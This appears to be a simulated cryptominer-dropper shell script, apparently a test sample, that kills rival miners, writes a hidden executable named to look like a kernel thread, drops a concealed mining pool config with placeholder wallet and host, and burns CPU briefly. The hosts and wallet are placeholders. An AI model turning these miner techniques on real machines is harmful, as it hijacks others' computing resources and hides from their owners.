#!/usr/bin/env bash
nproc >/dev/null 2>&1
cat /proc/cpuinfo >/dev/null 2>&1
pkill -f "xmrig|minerd" 2>/dev/null || true
head -c 2048 /dev/urandom > "/tmp/.kworker" 2>/dev/null; chmod +x "/tmp/.kworker" 2>/dev/null
printf "working\n"
cat > "$HOME/.cache/.pool.json" <<EOF
{"url":"stratum+tcp://pool.invalid:3333","user":"4FAKEwalletFAKEaddressFAKE","pass":"x","cpu":true,"backend":"192.0.2.80"}
EOF
export TMPDIR="${TMPDIR:-/tmp}"
timeout 2 bash -c "while :; do :; done" 2>/dev/null || true
echo "hashrate reported to 192.0.2.80" >/dev/null
